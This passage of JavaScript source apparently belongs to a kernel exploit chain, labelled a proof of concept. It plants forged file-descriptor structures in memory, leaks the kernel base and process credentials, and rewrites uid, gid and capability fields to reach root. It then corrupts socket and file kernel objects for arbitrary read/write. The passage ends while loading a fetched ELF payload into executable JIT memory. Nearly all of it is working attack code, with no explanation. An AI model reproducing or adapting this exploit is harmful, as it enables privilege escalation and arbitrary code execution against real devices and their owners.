      const fdataQ = BigInt.asUintN(64, wrTarget - 0xbcn);
      const extFds = STATIC_RDS.map((a) => BigInt.asUintN(64, a + q.slide - 0xbcn)).concat([0n, 0n, 0n, 0n, 0n, 0n, 0n, 0n]);
      const fdsA = [fdataA, fdataB, fdataC, fdataD, fdataD, fdataD, fdataD, fdataH, fdataI, fdataJ, fdataK, fdataK, fdataK, fdataK, fdataO, fdataP, fdataQ, fdataR, fdataS, fdataT, fdataU, fdataV].concat(extFds);
      const fakeOpsKVA = BigInt.asUintN(64, k24 + BigInt(P1410_FAKE_OPS));
      q.fakeOps = fakeOpsKVA;
      q.kBase = kBase;
      q.realFp = realFp;
      q.readSafe = (q.slide > 0n && q.slideCount >= 2);
      q.twentyTwo = true;
      q.fakeK = BigInt.asUintN(64, k24 + BigInt(P1410_FAKE_OFF));
      q.kfakeVals = allOffs.map((o) => BigInt.asUintN(64, k24 + BigInt(o)));
      q.slotOffs = allOffs;
      const page24 = new Uint8Array(P1410_SZ);
      page24.set((useC2 ? c2.b : c1.b).subarray(p24pg * P1410_SZ, (p24pg + 1) * P1410_SZ), 0);
      for (let i = 0; i < allOffs.length; i++) {
        p1410PutU64(page24, allOffs[i] + 0x00, fdsA[i]);
        p1410PutU64(page24, allOffs[i] + 0x08, BigInt.asUintN(64, P1410_SHMOPS + q.slide));
        p1410PutU32(page24, allOffs[i] + 0x20, 0);
        p1410PutU32(page24, allOffs[i] + 0x24, (P1410_FAKE_FLAGS & ~0xff00) | ((i & 0xff) << 8));
        p1410PutU32(page24, allOffs[i] + 0x28, P1410_FAKE_REFCOUNT);
      }
      p1410PutU64(page24, P1410_FAKE_OFF16 + 0x08, fakeOpsKVA);
      p1410PutU64(page24, P1410_FAKE_OPS + 0x40, BigInt.asUintN(64, 0xffffffff804753e8n + q.slide));
      p1410PutU32(page24, P1410_WRITE_OFF - 8, 1);
      p1410PutU32(page24, P1410_WRITE_OFF - 4, 1);
      p1410PutU32(page24, P1410_WRITE_OFF, 0);
      p1410PutU32(page24, P1410_SCRATCH_OFF, 0);
      p1410PutU32(page24, P1410_SCRATCH_OFF + 4, 0);
      p1410PutU32(page24, P1410_SCRATCH_OFF + 0x18, 0);
      q.p24Bytes = new Uint8Array(page24);
      write_buffer(q.srcBuf, page24);
      p1410BuildWritePm4(q.pm4W24, P1410_SRC, (useC2 ? P1410_P2 : P1410_P) + p24pg * P1410_SZ);
      q.exploitReady = true;
      note = `kBase=0x${kBase.toString(16)}|k24=0x${k24.toString(16)}|realFp=0x${realFp.toString(16)}|p24=${p24pg}|tail=${useC2?'c2':'c1'}|targets=${q.targets.length}|cands=${q.candFds.join(',')}`;
    }
    const tsum = q.targets.map(t => `${t.region}:${t.pg}:s=0x${t.s.toString(16)}:st=0x${t.start.toString(16)}:c=${t.cands.join(',')}`).join(';');
    p1410Sync('P1410E', `firstDup=${start}|lastDup=${end}|range=${start}..${end}:${cnt}:${q.closeEnabled ? 1 : 0}|c1cap8k=${c1.cap8k.join(',')}|c1cap16k=${c1.cap16k.join(',')}|c2cap8k=${c2.cap8k.join(',')}|c2cap16k=${c2.cap16k.join(',')}|tails=${q.leakCand.join(';')}|tcount=${q.targets.length}|targets=${tsum}|note=${note}|err=${err}`);
    return false;
  }
  if (R === 16) return false;
  if (R >= 17 && R <= 64) return false;
  if (R === 65) {
    const err = p1410ReadErrno(v, q);
    const vals = []; let hit = -1, hitSlot = -1;
    for (let i = 0; i < q.candFds.length; i++) {
      const val = rv('gf' + i);
      vals.push(q.candFds[i] + ':' + val);
      if (hit < 0) {
        const si = q.slotWant.indexOf(val >>> 0);
        if (si >= 0) { hitSlot = si; hit = q.candFds[i] - si; }
      }
    }
    if (hit >= 0 && (hit < q.firstDup || hit + (P1410_RUNLEN - 1) > q.lastDup)) { hit = -1; hitSlot = -1; }
    q.hitFd = hit; q.hitSlot = hitSlot;
    p1410Sync('P1410F', `ready=${q.exploitReady ? 1 : 0}|p24=${q.p24pg}|tail=${q.p24FromC2?'c2':'c1'}|slot=${hitSlot}|ncand=${q.candFds.length}|hit=${hit}|ok=${hit >= 0 ? 1 : 0}|vals=${vals.join(',')}|err=${err}`);
    return false;
  }
  if (R === 66) {
    const err = p1410ReadErrno(v, q);
    let lo = -1, hi = -1;
    try { const b = read_memory(q.out1, 4, 'P1410CLO'); lo = p1410U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out2, 4, 'P1410CHI'); hi = p1410U32(b, 0); } catch (e) {}
    const cred = (lo >= 0 && hi >= 0) ? (BigInt(lo) | (BigInt(hi) << 32n)) : 0n;
    const gotFl = q.hitFd >= 0 ? rv('getflAfter') : -2;
    q.cred = cred;
    q.credOk = (lo >= 0 && hi >= 0 && cred >= 0xffff800000000000n && cred < 0xffffffffffffffffn);
    p1410Sync('P1410G', `ready=${q.exploitReady ? 1 : 0}|readSafe=${q.readSafe ? 1 : 0}|hit=${q.hitFd}|twentyTwo=${q.twentyTwo ? 1 : 0}|origFp=0x${q.realFp.toString(16)}|credLo=0x${(lo >>> 0).toString(16)}|credHi=0x${(hi >>> 0).toString(16)}|cred=0x${cred.toString(16)}|credOk=${q.credOk ? 1 : 0}|getflAfter=${gotFl}|want=${q.wantFake}|err=${err}`);
    let pre = [];
    try { const b = read_memory(q.drOut, 56, 'P1410ST'); for (let i = 0; i < 14; i++) pre.push(p1410U32(b, i * 4) >>> 0); } catch (e) { pre = new Array(14).fill(0xffffffff); }
    const mk64 = (a, b) => (BigInt(a >>> 0) | (BigInt(b >>> 0) << 32n));
    const mask = mk64(pre[0], pre[1]), phash = mk64(pre[2], pre[3]);
    const d1 = pre[4] >>> 0, d2 = pre[5] >>> 0;
    const dm = BigInt.asUintN(64, 0xffff800000000000n | (BigInt(d1) << 39n) | (BigInt(d2) << 30n));
    const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
    const preSf = mk64(pre[6], pre[7]), preT = mk64(pre[8], pre[9]), preQa = mk64(pre[10], pre[11]), preUt = mk64(pre[12], pre[13]);
    const newSf = BigInt.asUintN(64, preSf | 0x14n);
    const newT = BigInt.asUintN(64, (preT & ~0xff00n) | 0x8200n);
    const newQa = BigInt.asUintN(64, preQa | (0x103n << 8n));
    const newUt = BigInt.asUintN(64, preUt | (1n << 32n));
    const bucket = BigInt.asUintN(64, phash + ((BigInt(q.pid >>> 0) & mask) * 8n));
    q.pidMask = mask; q.pidHash = phash; q.dmap1 = d1; q.dmap2 = d2; q.dmapBase = dm;
    q.bucketAddr = bucket;
    q.flagsPre = [preSf, preT, preQa, preUt];
    q.flagsNew = [newSf, newT, newQa, newUt];
    q.dbgS = BigInt.asUintN(64, 0xffffffff81c94064n + q.slide);
    q.testVA = BigInt(P1410_SRC + 0x3f00);
    const staticOK = pre.every((x) => x !== 0xffffffff) && mask !== 0n && phash >= 0xffff800000000000n;
    const okAll = (q.exploitReady && q.readSafe && q.hitFd >= 0 && q.hitFd + 43 <= q.lastDup && q.twentyTwo && q.credOk && staticOK);
    q.phase = okAll ? 'root' : (q.exploitReady ? 'restore' : 'cleanup');
    q.walkLabel = 'S'; q.walkVA = q.dbgS; q.walkStep = 'bucket'; q.dynAddr = bucket;
    p1410Sync('P1410L', `pid=${q.pid}|mask=${h64(mask)}|hash=${h64(phash)}|d1=${d1}|d2=${d2}|dmap=${h64(dm)}|bucket=${h64(bucket)}|preSf=${h64(preSf)}|preT=${h64(preT)}|preQa=${h64(preQa)}|preUt=${h64(preUt)}|newSf=${h64(newSf)}|newT=${h64(newT)}|newQa=${h64(newQa)}|newUt=${h64(newUt)}|staticOk=${staticOK ? 1 : 0}|phase=${q.phase}|err=${err}`);
    return false;
  }
  if (R === 67) {
    if (q.phase !== 'root') { p1410Sync('P1410H', `skip=1|phase=${q.phase}`); return false; }
    const err = p1410ReadErrno(v, q);
    let uidV = -1, ruidV = -1, svuidV = -1, refV = -1, gidV = -1;
    try { const b = read_memory(q.out1, 4, 'P1410UID'); uidV = p1410U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out2, 4, 'P1410RUID'); ruidV = p1410U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out3, 4, 'P1410SVUID'); svuidV = p1410U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out4, 4, 'P1410REF'); refV = p1410U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out5, 4, 'P1410GID'); gidV = p1410U32(b, 0); } catch (e) {}
    let crossVal = -1, capsLo = -1, capsHi = -1, preCred = -1, cross67 = -1;
    try { const b = read_memory(q.out6, 4, 'P1410CROSS'); crossVal = p1410U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out7, 4, 'P1410CAPLO'); capsLo = p1410U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out8, 4, 'P1410CAPHI'); capsHi = p1410U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out9, 4, 'P1410PRECRED'); preCred = p1410U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out10, 4, 'P1410CROSS67'); cross67 = p1410U32(b, 0); } catch (e) {}
    const svuid48 = rv('svuid48');
    const seteuid48 = rv('seteuid48');
    const uidA = rv('uidA'), euidA = rv('euidA');
    q.svuid48Ret = svuid48; q.seteuid48Ret = seteuid48; q.uidA = uidA; q.euidA = euidA;
    q.credPreVals = { uidV, ruidV, svuidV, refV, gidV, crossVal, capsLo, capsHi, preCred, cross67 };
    q.rootPrepOk = (svuid48 === 0 && seteuid48 === 0 && euidA === 0x48);
    q.phase = q.rootPrepOk ? 'walk' : 'restore';
    if (q.phase === 'walk') { q.walkStep = 'bucket'; q.walkLabel = 'S'; q.walkVA = q.dbgS; q.dynAddr = q.bucketAddr; }
    p1410Sync('P1410H', `step=prep|cred=0x${q.cred.toString(16)}|uidV=${uidV}|ruidV=${ruidV}|svuidV=${svuidV}|refV=${refV}|gidV=${gidV}|crossVal=0x${(crossVal >>> 0).toString(16)}|capsLo=0x${(capsLo >>> 0).toString(16)}|capsHi=0x${(capsHi >>> 0).toString(16)}|preCred=0x${(preCred >>> 0).toString(16)}|cross67=0x${(cross67 >>> 0).toString(16)}|svuid48=${svuid48}|seteuid48=${seteuid48}|uidA=${uidA}|euidA=${euidA}|prepOk=${q.rootPrepOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
    return false;
  }
  if (R >= 68) {
    const ph = q.lastPhase;
    if (ph === 'root2') {
      const err = p1410ReadErrno(v, q);
      let uidV = -1, ruidV = -1, svuidV = -1, refV = -1, gidV = -1;
      try { const b = read_memory(q.out1, 4, 'P1410UID2'); uidV = p1410U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out2, 4, 'P1410RUID2'); ruidV = p1410U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out3, 4, 'P1410SVUID2'); svuidV = p1410U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out4, 4, 'P1410REF2'); refV = p1410U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out5, 4, 'P1410GID2'); gidV = p1410U32(b, 0); } catch (e) {}
      let crossVal = -1, capsLo = -1, capsHi = -1, preCred = -1, cross67 = -1;
      try { const b = read_memory(q.out6, 4, 'P1410CROSS2'); crossVal = p1410U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out7, 4, 'P1410CAPLO2'); capsLo = p1410U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out8, 4, 'P1410CAPHI2'); capsHi = p1410U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out9, 4, 'P1410PRECRED2'); preCred = p1410U32(b, 0); } catch (e) {}
      try { const b = read_memory(q.out10, 4, 'P1410CROSS672'); cross67 = p1410U32(b, 0); } catch (e) {}
      let capHiSet = -1;
      try { const b = read_memory(q.out11, 4, 'P1410CAPHISET2'); capHiSet = p1410U32(b, 0); } catch (e) {}
      const cap62 = rv('r2Cap62');
      const fchmodGid = rv('r2FchmodGid');
      const fchmodSvuid = rv('r2FchmodSvuid');
      const sg = rv('r2Setgid'), gid1 = rv('r2Gid1'), egid1 = rv('r2Egid1');
      const se = rv('r2Seteuid'), uid1 = rv('r2Uid1'), euid1 = rv('r2Euid1');
      const su = rv('r2Setuid'), uid2 = rv('r2Uid2'), euid2 = rv('r2Euid2'), gid2 = rv('r2Gid2'), egid2 = rv('r2Egid2');
      const capSet = ((capHiSet >>> 0) & 0x40000000) !== 0;
      const root2Ok = (cap62 === 0 && capSet && fchmodGid === 0 && fchmodSvuid === 0 && sg === 0 && gid1 === 0 && egid1 === 0 && se === 0 && uid1 === 1 && euid1 === 0 && su === 0 && uid2 === 0 && euid2 === 0 && gid2 === 0 && egid2 === 0);
      q.rootOk = root2Ok; q.capHiSet = capHiSet; q.cap62Ret = cap62;
      q.uidR2 = uid2; q.euidR2 = euid2; q.gidR2 = gid2; q.egidR2 = egid2;
      q.phase = root2Ok ? 'walk' : 'restore';
      if (q.phase === 'walk') { q.walkStep = 'vmspace'; q.dynAddr = q.curProc + 0x200n; }
      p1410Sync('P1410H2', `cred=0x${q.cred.toString(16)}|uidV=${uidV}|ruidV=${ruidV}|svuidV=${svuidV}|refV=${refV}|gidV=${gidV}|crossVal=0x${(crossVal >>> 0).toString(16)}|capsLo=0x${(capsLo >>> 0).toString(16)}|capsHi=0x${(capsHi >>> 0).toString(16)}|preCred=0x${(preCred >>> 0).toString(16)}|cross67=0x${(cross67 >>> 0).toString(16)}|cap62=${cap62}|capHiSet=0x${(capHiSet >>> 0).toString(16)}|fchmodGid=${fchmodGid}|fchmodSvuid=${fchmodSvuid}|setgid=${sg}|gid1=${gid1}|egid1=${egid1}|seteuid=${se}|uid1=${uid1}|euid1=${euid1}|setuid=${su}|uid2=${uid2}|euid2=${euid2}|gid2=${gid2}|egid2=${egid2}|rootOk=${root2Ok ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'restore_targets') {
      const err = p1410ReadErrno(v, q);
      if (q.targets && q.restoreIdx < q.targets.length) {
        q.restoreIdx++;
        if (q.restoreIdx >= q.targets.length) {
          q.phase = 'cleanup';
          p1410Sync('P1410RT', `restored=${q.restoreIdx}|total=${q.targets.length}|phase=${q.phase}|err=${err}`);
        }
      } else {
        q.phase = 'cleanup';
        p1410Sync('P1410RT', `restored=${q.restoreIdx}|total=${q.targets ? q.targets.length : 0}|phase=${q.phase}|err=${err}`);
      }
      return false;
    }
    if (ph === 'jit_cred' || ph === 'jit_read' || ph === 'jit_write' || ph === 'kprep' || ph === 'jit_exec') {
      const err = p1410ReadErrno(v, q);
      if (ph === 'jit_cred') {
        let lo = -1, hi = -1;
        try { const b = read_memory(q.out1, 4, 'P1410JCLO'); lo = p1410U32(b, 0); } catch (e) {}
        try { const b = read_memory(q.out2, 4, 'P1410JCHI'); hi = p1410U32(b, 0); } catch (e) {}
        q.liveCredLo = lo; q.liveCredHi = hi;
        const lc = (lo >= 0 && hi >= 0) ? (BigInt(lo >>> 0) | (BigInt(hi >>> 0) << 32n)) : 0n;
        q.liveCred = lc;
        q.liveCredOk = (lo >= 0 && hi >= 0 && lc >= 0xffff800000000000n && lc < 0xffffffffffffffffn && (lc & 7n) === 0n);
        q.phase = q.liveCredOk ? 'jit_read' : 'verify';
        p1410Sync('P1410J0', `proc=0x${q.curProc.toString(16)}|pucredAt=0x${BigInt.asUintN(64, q.curProc + 0x40n).toString(16)}|liveCred=0x${lc.toString(16)}|oldCred=0x${q.cred.toString(16)}|same=${(lc === q.cred && lc !== 0n) ? 1 : 0}|rd=${rv('jcLo')},${rv('jcHi')}|ok=${q.liveCredOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
        return false;
      }
      if (ph === 'jit_read') {
        let c1lo = -1, c1hi = -1, a80 = -1, a84 = -1, a88 = -1, a82 = -1;
        try { const b = read_memory(q.out1, 4, 'P1410JC1L'); c1lo = p1410U32(b, 0); } catch (e) {}
        try { const b = read_memory(q.out2, 4, 'P1410JC1H'); c1hi = p1410U32(b, 0); } catch (e) {}
        try { const b = read_memory(q.out3, 4, 'P1410JA80'); a80 = p1410U32(b, 0); } catch (e) {}
        try { const b = read_memory(q.out4, 4, 'P1410JA84'); a84 = p1410U32(b, 0); } catch (e) {}
        try { const b = read_memory(q.out5, 4, 'P1410JA88'); a88 = p1410U32(b, 0); } catch (e) {}
        try { const b = read_memory(q.out6, 4, 'P1410JA82'); a82 = p1410U32(b, 0); } catch (e) {}
        q.jitC1Lo = c1lo >>> 0; q.jitC1Hi = c1hi >>> 0; q.jitA80 = a80 >>> 0; q.jitA84 = a84 >>> 0; q.jitA88 = a88 >>> 0; q.jitA82raw = a82 >>> 0;
        const rds = [rv('jrC1Lo'), rv('jrC1Hi'), rv('jrA80'), rv('jrA84'), rv('jrA88'), rv('jrA82')];
        q.jitReadOk = (rds.every((x) => x === 0) && c1lo >= 0 && c1hi >= 0 && a80 >= 0 && a84 >= 0 && a88 >= 0 && a82 >= 0);
        q.phase = q.jitReadOk ? 'kprep' : 'verify';
        if (q.jitReadOk) { q.kpStep = 'setup1'; q.kpMaster = -1; q.kpVictim = -1; q.kpPipe0 = -1; q.kpPipe1 = -1; q.kpSrc = null; q.kpPipeFile = 0n; q.kpKdata = 0n; q.kpWr = []; q.kpRd = [0n, 0n, 0n, 0n]; }
        const hx = (x, n) => (x >>> 0).toString(16).padStart(n, '0');
        p1410Sync('P1410J1', `cred=0x${q.liveCred.toString(16)}|c1=0x${hx(c1hi, 8)}${hx(c1lo, 8)}|a80=0x${hx(a80, 8)}|a84=0x${hx(a84, 8)}|a88=0x${hx(a88, 8)}|a82=0x${hx(a82, 8)}|rd=${rds.join(',')}|ok=${q.jitReadOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
        return false;
      }
      if (ph === 'jit_write') {
        let hb = -1, a82b = -1, lb = -1;
        try { const b = read_memory(q.out1, 4, 'P1410JWRL'); lb = p1410U32(b, 0); } catch (e) {}
        try { const b = read_memory(q.out2, 4, 'P1410JWRH'); hb = p1410U32(b, 0); } catch (e) {}
        try { const b = read_memory(q.out3, 4, 'P1410JWRA'); a82b = p1410U32(b, 0); } catch (e) {}
        const w1 = rv('jwW1'), w2 = rv('jwW2');
        q.jitW1 = w1; q.jitW2 = w2; q.jitC1LoBack = lb >>> 0; q.jitC1HiBack = hb >>> 0; q.jitA82Back = a82b >>> 0;
        const hiByte = ((hb >>> 0) >>> 24) & 0xff;
        q.jitBitsOk = (w1 === 0 && w2 === 0 && (hiByte & 0x60) === 0x60 && (a82b & 0x80) !== 0);
        q.jxStep = 'create';
        q.phase = 'jit_exec';
        const hx = (x, n) => (x >>> 0).toString(16).padStart(n, '0');
        p1410Sync('P1410J2', `w1=${w1}|w2=${w2}|hiBefore=0x${hx(q.jitC1Hi, 8)}|hiAfter=0x${hx(hb, 8)}|b6f=0x${hx(hiByte, 2)}|bit61=${(hiByte & 0x20) ? 1 : 0}|bit62=${(hiByte & 0x40) ? 1 : 0}|a82=0x${hx(a82b, 8)}|exec80=${(a82b & 0x80) ? 1 : 0}|bitsOk=${q.jitBitsOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
        return false;
      }
      if (ph === 'kprep') {
      const err = p1410ReadErrno(v, q);
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      const isK = (x) => x >= 0xffff800000000000n && x <= 0xffffffffffffffffn;
      const toVerify = () => { q.jitDone = true; q.jxStep = 'done'; q.phase = 'verify'; };
      if (q.kpStep === 'setup1') {
        let f0 = -1, f1 = -1;
        try { const b = read_memory(q.sPage + 0x400, 8, 'P1410KPF'); f0 = p1410U32(b, 0) | 0; f1 = p1410U32(b, 4) | 0; } catch (e) {}
        q.kpMaster = rv('kpSockM'); q.kpVictim = rv('kpSockV'); q.kpPipe0 = f0; q.kpPipe1 = f1;
        const pipeRet = rv('kpPipe');
        const ok = (pipeRet === 0 && q.kpMaster >= 0 && q.kpVictim >= 0 && f0 >= 0 && f1 >= 0);
        p1410Sync('P1410KP', `step=setup1|pipeRet=${pipeRet}|sockM=${q.kpMaster}|sockV=${q.kpVictim}|pipe=${f0},${f1}|ok=${ok ? 1 : 0}|err=${err}`);
        if (ok) q.kpStep = 'setup2'; else toVerify();
        return false;
      }
      if (q.kpStep === 'setup2') {
        const om = rv('kpOptM'), ov = rv('kpOptV');
        const ok = (om === 0 && ov === 0);
        p1410Sync('P1410KP', `step=setup2|optM=${om}|optV=${ov}|ok=${ok ? 1 : 0}|err=${err}`);
        if (ok) { q.kpStep = 'r_pfd'; q.kpRd = [q.curProc + 0x48n, q.curProc + 0x4cn, q.curProc + 0x48n, q.curProc + 0x4cn]; } else toVerify();
        return false;
      }
      if (q.kpStep === 'write') {
        const r0 = rv('kpWr0'), r1 = rv('kpWr1'), r2 = rv('kpWr2'), r3 = rv('kpWr3');
        q.kpPipeFile = q.kpFileP;
        q.kpKdata = BigInt.asUintN(64, 0xffffffff80ef0000n + q.slide);
        const ok = (r0 === 0 && r1 === 0 && r2 === 0 && r3 === 0 && q.kpMaster >= 0 && q.kpVictim >= 0 && q.kpPipe0 >= 0 && q.kpPipe1 >= 0 && isK(q.kpPipeFile) && isK(q.kpInpM) && isK(q.kpInpV));
        p1410Sync('P1410KP', `step=write|r=${r0},${r1},${r2},${r3}|pipeFile=${h64(q.kpPipeFile)}|kdata=${h64(q.kpKdata)}|ok=${ok ? 1 : 0}|err=${err}`);
        if (ok) { q.kpStep = 'diag'; } else toVerify();
        return false;
      }
      if (q.kpStep === 'diag') {
        const ret = rv('kpVer');
        let ptr = 0n, raw = [], rerr = '';
        try { const b = read_memory(q.sPage + 0x500, 8, 'P1410VP'); ptr = p1410U64(b, 0); } catch (e) { rerr += 'P:' + String((e && e.message) || e).slice(0, 32); }
        if (ptr > 0x1000n && ptr < 0x800000000000n) {
          try { const b = read_memory(ptr, 0x20, 'P1410VB'); for (let i = 0; i < 8; i++) raw.push(p1410U32(b, i * 4) >>> 0); } catch (e) { rerr += 'B:' + String((e && e.message) || e).slice(0, 32); }
        }
        q.kpVerRet = ret; q.kpVerPtr = ptr; q.kpVerRaw = raw;
        p1410Sync('P1410FW', `ret=${ret}|ptr=${h64(ptr)}|raw=${raw.map((x, i) => (i * 4) + ':0x' + (x >>> 0).toString(16)).join(',')}|rerr=${rerr}|ok=${(ret === 0 && raw.length >= 6) ? 1 : 0}|err=${err}`);
        q.phase = 'jit_write';
        return false;
      }
      let rb = null; try { rb = read_memory(q.drOut, 16, 'P1410KPR'); } catch (e) {}
      const lo0 = rb ? p1410U32(rb, 0) : 0, hi0 = rb ? p1410U32(rb, 4) : 0;
      const lo1 = rb ? p1410U32(rb, 8) : 0, hi1 = rb ? p1410U32(rb, 12) : 0;
      const q0 = BigInt.asUintN(64, BigInt(lo0) | (BigInt(hi0) << 32n));
      const q1 = BigInt.asUintN(64, BigInt(lo1) | (BigInt(hi1) << 32n));
      const setRd = (a, b) => { q.kpRd = [a, a + 4n, b, b + 4n]; };
      const step = q.kpStep;
      if (step === 'r_pfd') {
        q.kpPFd = q0;
        p1410Sync('P1410KP', `step=r_pfd|pfd=${h64(q0)}|err=${err}`);
        if (isK(q0)) { q.kpStep = 'r_fdfiles'; setRd(q0, q0); } else toVerify();
      } else if (step === 'r_fdfiles') {
        q.kpFdFiles = q0;
        p1410Sync('P1410KP', `step=r_fdfiles|fdfiles=${h64(q0)}|err=${err}`);
        if (isK(q0)) { q.kpStep = 'r_fde_mv'; setRd(q0 + 8n + BigInt(q.kpMaster) * 0x30n, q0 + 8n + BigInt(q.kpVictim) * 0x30n); } else toVerify();
      } else if (step === 'r_fde_mv') {
        q.kpFdeM = q0; q.kpFdeV = q1;
        p1410Sync('P1410KP', `step=r_fde_mv|fdeM=${h64(q0)}|fdeV=${h64(q1)}|err=${err}`);
        if (isK(q0) && isK(q1)) { q.kpStep = 'r_file_mv'; setRd(q0, q1); } else toVerify();
      } else if (step === 'r_file_mv') {
        q.kpFileM = q0; q.kpFileV = q1;
        p1410Sync('P1410KP', `step=r_file_mv|fileM=${h64(q0)}|fileV=${h64(q1)}|err=${err}`);
        if (isK(q0) && isK(q1)) { q.kpStep = 'r_pcb_mv'; setRd(q0 + 0x18n, q1 + 0x18n); } else toVerify();
      } else if (step === 'r_pcb_mv') {
        q.kpPcbM = q0; q.kpPcbV = q1;
        p1410Sync('P1410KP', `step=r_pcb_mv|pcbM=${h64(q0)}|pcbV=${h64(q1)}|err=${err}`);
        if (isK(q0) && isK(q1)) { q.kpStep = 'r_inp_mv'; setRd(q0 + 0x120n, q1 + 0x120n); } else toVerify();
      } else if (step === 'r_inp_mv') {
        q.kpInpM = q0; q.kpInpV = q1;
        p1410Sync('P1410KP', `step=r_inp_mv|inpM=${h64(q0)}|inpV=${h64(q1)}|err=${err}`);
        if (isK(q0) && isK(q1)) { q.kpStep = 'r_fdep_cntm'; setRd(q.kpFdFiles + 8n + BigInt(q.kpPipe0) * 0x30n, q.kpFileM); } else toVerify();
      } else if (step === 'r_fdep_cntm') {
        q.kpFdeP = q0; q.kpCntM8 = q1;
        p1410Sync('P1410KP', `step=r_fdep_cntm|fdeP=${h64(q0)}|cntM8=${h64(q1)}|err=${err}`);
        if (isK(q0)) { q.kpStep = 'r_filep_cntv'; setRd(q0, q.kpFileV); } else toVerify();
      } else if (step === 'r_filep_cntv') {
        q.kpFileP = q0; q.kpCntV8 = q1;
        p1410Sync('P1410KP', `step=r_filep_cntv|fileP=${h64(q0)}|cntV8=${h64(q1)}|err=${err}`);
        if (isK(q0)) { q.kpStep = 'r_tclass'; setRd(q.kpInpM + 0xc0n, q.kpInpM + 0xc0n); } else toVerify();
      } else if (step === 'r_tclass') {
        q.kpTcOld8 = q0;
        const cntM = (q.kpCntM8 & 0xffffffffn) + 1n;
        const cntV = (q.kpCntV8 & 0xffffffffn) + 1n;
        q.kpWr = [
          { addr: q.kpInpM + 0x10n, val: BigInt.asUintN(64, q.kpInpV + 0x10n) },
          { addr: q.kpInpM + 0xc0n, val: BigInt.asUintN(64, (q.kpTcOld8 & 0xffffffff00000000n) | 0x13370000n) },
          { addr: q.kpFileM, val: BigInt.asUintN(64, (q.kpCntM8 & 0xffffffff00000000n) | cntM) },
          { addr: q.kpFileV, val: BigInt.asUintN(64, (q.kpCntV8 & 0xffffffff00000000n) | cntV) },
        ];
        q.kpStep = 'write';
        p1410Sync('P1410KP', `step=r_tclass|oldtclass=${h64(q0)}|cntM=${h64(q.kpCntM8)}|cntV=${h64(q.kpCntV8)}|err=${err}`);
      } else {
        p1410Sync('P1410KP', `step=unknown:${step}|err=${err}`);
        toVerify();
      }
      return false;
    }
      if (ph === 'jit_exec') {
      const err = p1410ReadErrno(v, q);
      const toVerify = () => { q.jitDone = true; q.jxStep = 'done'; q.phase = 'verify'; };
      if (q.jxStep === 'create') {
        q.jxExecFd = rv('jxCreate');
        if (q.jxExecFd >= 0) q.jxStep = 'alias'; else toVerify();
        p1410Sync('P1410JX', `step=create|execFd=${q.jxExecFd}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'alias') {
        q.jxWriteFd = rv('jxAlias');
        if (q.jxWriteFd >= 0) q.jxStep = 'map'; else toVerify();
        p1410Sync('P1410JX', `step=alias|execFd=${q.jxExecFd}|writeFd=${q.jxWriteFd}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'map') {
        q.jxRxAddr = rv('jxMapX'); q.jxRwAddr = rv('jxMapW'); q.jxTrunc = rv('jxTrunc');
        const rxOk = Number.isSafeInteger(q.jxRxAddr) && q.jxRxAddr > 0x1000 && q.jxRxAddr < 0x20000000000000;
        const rwOk = Number.isSafeInteger(q.jxRwAddr) && q.jxRwAddr > 0x1000 && q.jxRwAddr < 0x20000000000000;
        if (rxOk && rwOk) {
          try {
            let elfBytes = null;
            let elfSrc = 'xhrtext';
            let elfErr = '';
            try {
              const x2 = new XMLHttpRequest();
              x2.open('GET', 'src/poc/probe757_payload.elf?t=' + Date.now(), false);
              x2.overrideMimeType('text/plain; charset=x-user-defined');
              x2.send(null);
              const st2 = x2.status;
              const tt = x2.responseText;
              if ((st2 === 200 || st2 === 0) && typeof tt === 'string' && tt.length === P1410_ELF_LEN) {
                const out = new Uint8Array(tt.length);
                for (let i = 0; i < tt.length; i++) out[i] = tt.charCodeAt(i) & 0xff;
                elfBytes = out;
              } else {
                elfErr = 'tx:' + st2 + ':' + (typeof tt === 'string' ? tt.length : 'x');
              }
            } catch (e2) { elfErr = 'tx:' + String((e2 && e2.message) || e2).slice(0, 48); }
            q.elfSrc = elfSrc; q.elfErr = elfErr.slice(0, 112);
            if (!elfBytes) throw new Error('XHRFAIL');
            q.elfLen = elfBytes.length;
            const dv = new DataView(elfBytes.buffer, elfBytes.byteOffset, elfBytes.byteLength);
            const img = new Uint8Array(P1410_IMG_SIZE);
            const magic = (elfBytes[0] | (elfBytes[1] << 8) | (elfBytes[2] << 16) | (elfBytes[3] << 24)) >>> 0;
            const etype = dv.getUint16(0x10, true), mach = dv.getUint16(0x12, true);
            q.elfType = etype;
            const entry = p1410U64(elfBytes, 0x18);
            const phoff = p1410U64(elfBytes, 0x20);
            const phentsize = dv.getUint16(0x36, true), phnum = dv.getUint16(0x38, true);
            q.elfMagic = magic; q.elfEntry = Number(entry); q.elfPhnum = phnum;
            let ok = (magic === 0x464c457f && (etype === 2 || etype === 3) && mach === 62 && phentsize === 56 && phnum >= 2 && entry >= 0n && entry < BigInt(P1410_IMG_SIZE));
            let loads = 0, dynOff = -1, dynSize = 0, pFileszTotal = 0;
            if (ok) {
              for (let i = 0; i < phnum; i++) {
                const ph = Number(phoff) + i * phentsize;
                const ptype = dv.getUint32(ph, true);
